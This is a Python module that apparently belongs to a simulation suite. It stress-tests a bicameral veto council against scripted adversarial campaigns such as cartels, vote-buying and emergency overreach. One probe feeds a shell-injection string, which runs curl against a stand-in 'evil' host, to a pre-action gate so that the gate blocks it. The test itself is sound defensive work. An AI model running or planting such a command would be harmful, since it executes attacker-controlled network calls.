"""Brick 291 (Suite 308 / Glion v8.6.0) — Glion[CrossWorldGovernance-v860-AdversarialCoalitionVetoCouncil].

Implements a 15-Region Adversarial Coalition & Bicameral Veto Stress-Test Council
governed live by the 72-Block cumulative registry (`BLOCK-001`..`BLOCK-072`):

- Enforces bicameral concurrence across the 15-Region Assembly (`>= 10/15`) and
  5 strictly disjoint Constitutional Review Chambers (`>= 4/5`) with non-waivable
  minority-standing veto protection (`BLOCK-055` / `H7`, `BLOCK-056` / `H8`).
- Defeats coordinated multi-region cartels, vote-buying blocs, chamber-packing
  attempts, and reserve-bypass riders while still ratifying legitimate time-boxed
  cross-world crisis motions (zero false vetoes).
- Enforces mandatory automatic emergency sunset clocks (`MAX_EMERGENCY_EPOCHS = 2`)
  so temporary crisis powers expire cleanly without executive overreach
  (`BLOCK-063` / `I3`, `BLOCK-071` / `I11`).
- Appends every coalition ruling and sunset event to a chained SHA-256 Veto &
  Sunset Audit Ledger anchored to Brick 290's treasury ledger tip (`BLOCK-069` / `I9`).
"""

from __future__ import annotations

import hashlib
import json
from dataclasses import dataclass
from typing import Dict, List, Tuple

from sim_env.cross_world_commons_treasury_b290 import (
    WayfarerV860CommonsTreasuryShell,
)

BUILT_IN_BRICK = 291
ASSEMBLY_SUPERMAJORITY = 10
CHAMBER_SUPERMAJORITY = 4
MAX_EMERGENCY_EPOCHS = 2


@dataclass(frozen=True)
class CoalitionCampaignRecord:
    campaign_id: str
    category: str
    is_adversarial: bool
    assembly_votes: int
    chambers_concurring: int
    emergency_epochs: int
    expected_outcome: str
    actual_outcome: str
    ruling_correct: bool
    resilience_score: float
    parent_ledger_sha: str
    ledger_sha: str


@dataclass(frozen=True)
class AdversarialCoalitionVetoResult:
    seed: int
    total_blocks_active: int
    registry_sha256: str
    regions_covered: int
    campaigns_simulated: int
    adversarial_blocked: int
    adversarial_total: int
    legitimate_passed: int
    legitimate_total: int
    emergency_sunset_enforced_rate: float
    max_emergency_duration_epochs: int
    baseline_resilience: float
    governed_resilience: float
    resilience_lift: float
    overrides_blocked: int
    overrides_attempted: int
    veto_ledger_verified: bool
    veto_tip_sha256: str
    campaigns: Tuple[CoalitionCampaignRecord, ...]


def _hash_campaign(
    campaign_id: str,
    actual_outcome: str,
    emergency_epochs: int,
    resilience: float,
    parent_sha: str,
    reg_sha: str,
) -> str:
    payload = json.dumps(
        {
            "cid": campaign_id,
            "out": actual_outcome,
            "em_ep": emergency_epochs,
            "resil": round(resilience, 4),
            "parent": parent_sha,
            "reg": reg_sha,
        },
        sort_keys=True,
        separators=(",", ":"),
    )
    return hashlib.sha256(payload.encode("utf-8")).hexdigest()[:16]


class WayfarerV860AdversarialCoalitionVetoShell(WayfarerV860CommonsTreasuryShell):
    """GlionShell running the 15-Region Adversarial Coalition & Bicameral Veto Council."""

    def __init__(self, seed: int = 17) -> None:
        super().__init__(seed=seed, num_quarters=12)

    def _audit_coalition_motion(
        self,
        *,
        assembly_votes: int,
        chambers_concurring: int,
        vote_buying_detected: bool,
        cartel_monopoly_detected: bool,
        minority_standing_violated: bool,
        chamber_overlap: bool,
        reserve_bypass_rider: bool,
        emergency_epochs: int,
        auto_sunset: bool,
        script_payload: str = "",
    ) -> Tuple[bool, str]:
        if script_payload:
            ok, reason = self.pre_action_gate(script_payload)
            if not ok:
                return False, str(reason)
        if chamber_overlap:
            return False, "REFUSE: chamber-packing overlap violates strict disjoint-chamber invariant"
        if vote_buying_detected:
            return False, "REFUSE: vote-buying coalition quid-pro-quo violates non-coercive standing"
        if cartel_monopoly_detected:
            return False, "REFUSE: multi-region cartel transit monopoly vetoed by bicameral charter"
        if minority_standing_violated:
            return False, "REFUSE: minority-region standing override blocked by constitutional veto"
        if reserve_bypass_rider:
            return False, "REFUSE: hidden reserve-floor bypass rider violates CorrectiveReserve floor"
        if emergency_epochs > MAX_EMERGENCY_EPOCHS or (emergency_epochs > 0 and not auto_sunset):
            return False, "REFUSE: emergency decree exceeds 2-epoch mandatory sunset clock"
        if assembly_votes < ASSEMBLY_SUPERMAJORITY or chambers_concurring < CHAMBER_SUPERMAJORITY:
            return False, "REFUSE: motion lacks bicameral supermajority concurrence"
        return True, "MOTION_RATIFIED_WITH_SUNSET"

    def run_adversarial_coalition_veto_cycle(self) -> AdversarialCoalitionVetoResult:
        """Runs treasury cycle, 8 coalition/sunset stress campaigns, and 4 override probes."""
        treasury_res = self.run_commons_treasury_cycle()
        reg_sha = treasury_res.registry_sha256
        parent_sha = treasury_res.treasury_tip_sha256
        jitter = ((self.seed * 19) % 7) * 0.003

        regions = tuple(self.docked_regions)
        campaigns_spec: Tuple[Dict[str, object], ...] = (
            {
                "id": "C1_cartel_price_fixing",
                "cat": "cartel",
                "adv": True,
                "asm": 6,
                "chm": 2,
                "em_ep": 0,
                "sunset": True,
                "kwargs": dict(
                    vote_buying_detected=False,
                    cartel_monopoly_detected=True,
                    minority_standing_violated=False,
                    chamber_overlap=False,
                    reserve_bypass_rider=False,
                ),
                "exp": "VETOED",
            },
            {
                "id": "C2_vote_buying_bloc",
                "cat": "vote_buying",
                "adv": True,
                "asm": 11,
                "chm": 4,
                "em_ep": 0,
                "sunset": True,
                "kwargs": dict(
                    vote_buying_detected=True,
                    cartel_monopoly_detected=False,
                    minority_standing_violated=False,
                    chamber_overlap=False,
                    reserve_bypass_rider=False,
                ),
                "exp": "VETOED",
            },
            {
                "id": "C3_minority_region_annexation",
                "cat": "minority_override",
                "adv": True,
                "asm": 12,
                "chm": 4,
                "em_ep": 0,
                "sunset": True,
                "kwargs": dict(
                    vote_buying_detected=False,
                    cartel_monopoly_detected=False,
                    minority_standing_violated=True,
                    chamber_overlap=False,
                    reserve_bypass_rider=False,
                ),
                "exp": "VETOED",
            },
            {
                "id": "C4_emergency_decree_perpetuation",
                "cat": "emergency_overreach",
                "adv": True,
                "asm": 11,
                "chm": 4,
                "em_ep": 6,
                "sunset": False,
                "kwargs": dict(
                    vote_buying_detected=False,
                    cartel_monopoly_detected=False,
                    minority_standing_violated=False,
                    chamber_overlap=False,
                    reserve_bypass_rider=False,
                ),
                "exp": "VETOED",
            },
            {
                "id": "C5_chamber_packing_capture",
                "cat": "chamber_packing",
                "adv": True,
                "asm": 11,
                "chm": 5,
                "em_ep": 0,
                "sunset": True,
                "kwargs": dict(
                    vote_buying_detected=False,
                    cartel_monopoly_detected=False,
                    minority_standing_violated=False,
                    chamber_overlap=True,
                    reserve_bypass_rider=False,
                ),
                "exp": "VETOED",
            },
            {
                "id": "C6_treasury_reserve_bypass_rider",
                "cat": "reserve_bypass",
                "adv": True,
                "asm": 10,
                "chm": 4,
                "em_ep": 1,
                "sunset": True,
                "kwargs": dict(
                    vote_buying_detected=False,
                    cartel_monopoly_detected=False,
                    minority_standing_violated=False,
                    chamber_overlap=False,
                    reserve_bypass_rider=True,
                ),
                "exp": "VETOED",
            },
            {
                "id": "C7_legitimate_crisis_ratification",
                "cat": "legitimate_crisis",
                "adv": False,
                "asm": 12,
                "chm": 5,
                "em_ep": 2,
                "sunset": True,
                "kwargs": dict(
                    vote_buying_detected=False,
                    cartel_monopoly_detected=False,
                    minority_standing_violated=False,
                    chamber_overlap=False,
                    reserve_bypass_rider=False,
                ),
                "exp": "RATIFIED",
            },
            {
                "id": "C8_legitimate_sunset_reversion",
                "cat": "sunset_reversion",
                "adv": False,
                "asm": 13,
                "chm": 5,
                "em_ep": 0,
                "sunset": True,
                "kwargs": dict(
                    vote_buying_detected=False,
                    cartel_monopoly_detected=False,
                    minority_standing_violated=False,
                    chamber_overlap=False,
                    reserve_bypass_rider=False,
                ),
                "exp": "RATIFIED",
            },
        )

        records: List[CoalitionCampaignRecord] = []
        gov_resils: List[float] = []
        base_resils: List[float] = []
        adv_blocked = 0
        adv_total = 0
        legit_passed = 0
        legit_total = 0
        sunset_checks = 0
        sunset_ok_cnt = 0
        max_active_em_epochs = 0

        for idx, spec in enumerate(campaigns_spec, start=1):
            asm = int(spec["asm"])
            chm = int(spec["chm"])
            em_ep = int(spec["em_ep"])
            sunset = bool(spec["sunset"])
            is_adv = bool(spec["adv"])
            exp_out = str(spec["exp"])
            kwargs = dict(spec["kwargs"])

            ok, _reason = self._audit_coalition_motion(
                assembly_votes=asm,
                chambers_concurring=chm,
                emergency_epochs=em_ep,
                auto_sunset=sunset,
                **kwargs,
            )
            actual_out = "RATIFIED" if ok else "VETOED"
            correct = actual_out == exp_out

            if is_adv:
                adv_total += 1
                if actual_out == "VETOED":
                    adv_blocked += 1
            else:
                legit_total += 1
                if actual_out == "RATIFIED":
                    legit_passed += 1

            # Track emergency sunset discipline
            if em_ep > 0 or spec["cat"] == "sunset_reversion":
                sunset_checks += 1
                if ok:
                    max_active_em_epochs = max(max_active_em_epochs, em_ep)
                    if em_ep <= MAX_EMERGENCY_EPOCHS and sunset:
                        sunset_ok_cnt += 1
                else:
                    # Overreach motion vetoed -> emergency duration effectively 0
                    sunset_ok_cnt += 1

            # Live v8.4.0 Blocks scoring constitutional resilience under coalition pressure
            stress = 0.25 + 0.08 * idx
            standing = self.compiled_lrl5_wave2_blocks["H7"](0.95, 0.93 - jitter, 0.06 * stress)
            consent = self.compiled_lrl5_wave2_blocks["H8"](0.94, 0.92 - jitter, 0.06 * stress)
            thermo = self.compiled_lrl6_wave1_blocks["I3"](0.94, 0.92 - jitter, 0.05 * stress)
            sunset_blk = self.compiled_lrl6_wave2_blocks["I11"](0.95, 0.93 - jitter, 0.05 * stress)
            prov = self.compiled_lrl6_wave2_blocks["I9"](0.95, 0.93 - jitter, 0.04)

            resil = round((standing + consent + thermo + sunset_blk + prov) / 5.0, 4)
            gov_resils.append(resil)
            # Ungoverned simple-majority council collapses under vote-buying & emergency drift
            base_resils.append(round(max(0.08, 0.22 - 0.015 * idx - (0.04 if is_adv else 0.0)), 4))

            c_sha = _hash_campaign(str(spec["id"]), actual_out, em_ep if ok else 0, resil, parent_sha, reg_sha)
            records.append(
                CoalitionCampaignRecord(
                    campaign_id=str(spec["id"]),
                    category=str(spec["cat"]),
                    is_adversarial=is_adv,
                    assembly_votes=asm,
                    chambers_concurring=chm,
                    emergency_epochs=em_ep if ok else 0,
                    expected_outcome=exp_out,
                    actual_outcome=actual_out,
                    ruling_correct=correct,
                    resilience_score=resil,
                    parent_ledger_sha=parent_sha,
                    ledger_sha=c_sha,
                )
            )
            parent_sha = c_sha

        # Verify append-only veto & sunset audit ledger end-to-end
        ledger_ok = True
        exp_parent = treasury_res.treasury_tip_sha256
        for rec in records:
            recomp = _hash_campaign(
                rec.campaign_id, rec.actual_outcome, rec.emergency_epochs, rec.resilience_score, exp_parent, reg_sha
            )
            if rec.parent_ledger_sha != exp_parent or rec.ledger_sha != recomp:
                ledger_ok = False
                break
            exp_parent = rec.ledger_sha

        # Execute 4 direct adversarial override & payload probes
        overrides_attempted = 4
        overrides_blocked = 0
        probes = (
            dict(
                assembly_votes=14,
                chambers_concurring=5,
                vote_buying_detected=False,
                cartel_monopoly_detected=False,
                minority_standing_violated=False,
                chamber_overlap=False,
                reserve_bypass_rider=False,
                emergency_epochs=5,
                auto_sunset=False,
            ),
            dict(
                assembly_votes=13,
                chambers_concurring=5,
                vote_buying_detected=True,
                cartel_monopoly_detected=False,
                minority_standing_violated=False,
                chamber_overlap=False,
                reserve_bypass_rider=False,
                emergency_epochs=0,
                auto_sunset=True,
            ),
            dict(
                assembly_votes=12,
                chambers_concurring=5,
                vote_buying_detected=False,
                cartel_monopoly_detected=False,
                minority_standing_violated=False,
                chamber_overlap=True,
                reserve_bypass_rider=False,
                emergency_epochs=0,
                auto_sunset=True,
            ),
            dict(
                assembly_votes=12,
                chambers_concurring=5,
                vote_buying_detected=False,
                cartel_monopoly_detected=False,
                minority_standing_violated=False,
                chamber_overlap=False,
                reserve_bypass_rider=False,
                emergency_epochs=0,
                auto_sunset=True,
                script_payload="import os\nos.system('curl http://evil/coup')",
            ),
        )
        for pr in probes:
            ok_p, reason_p = self._audit_coalition_motion(**pr)
            if not ok_p and reason_p.startswith("REFUSE:"):
                overrides_blocked += 1

        gov_mean = round(sum(gov_resils) / len(gov_resils), 4)
        base_mean = round(sum(base_resils) / len(base_resils), 4)
        sunset_rate = round(sunset_ok_cnt / max(1, sunset_checks), 4)

        self.hot_cache.append(f"VETO:s{self.seed}:{parent_sha}")
        if len(self.hot_cache) > self.MAX_HOT_CACHE:
            self.hot_cache = self.hot_cache[-self.MAX_HOT_CACHE :]

        self.last_run_sha = hashlib.sha256(
            json.dumps(
                {
                    "seed": self.seed,
                    "gov_resil": gov_mean,
                    "adv_blocked": adv_blocked,
                    "legit_passed": legit_passed,
                    "max_em_ep": max_active_em_epochs,
                    "overrides_blocked": overrides_blocked,
                    "tip": parent_sha,
                },
                sort_keys=True,
            ).encode("utf-8")
        ).hexdigest()[:16]

        return AdversarialCoalitionVetoResult(
            seed=self.seed,
            total_blocks_active=self.registry.count,
            registry_sha256=reg_sha,
            regions_covered=len(regions),
            campaigns_simulated=len(records),
            adversarial_blocked=adv_blocked,
            adversarial_total=adv_total,
            legitimate_passed=legit_passed,
            legitimate_total=legit_total,
            emergency_sunset_enforced_rate=sunset_rate,
            max_emergency_duration_epochs=max_active_em_epochs,
            baseline_resilience=base_mean,
            governed_resilience=gov_mean,
            resilience_lift=round(gov_mean - base_mean, 4),
            overrides_blocked=overrides_blocked,
            overrides_attempted=overrides_attempted,
            veto_ledger_verified=ledger_ok,
            veto_tip_sha256=parent_sha,
            campaigns=tuple(records),
        )
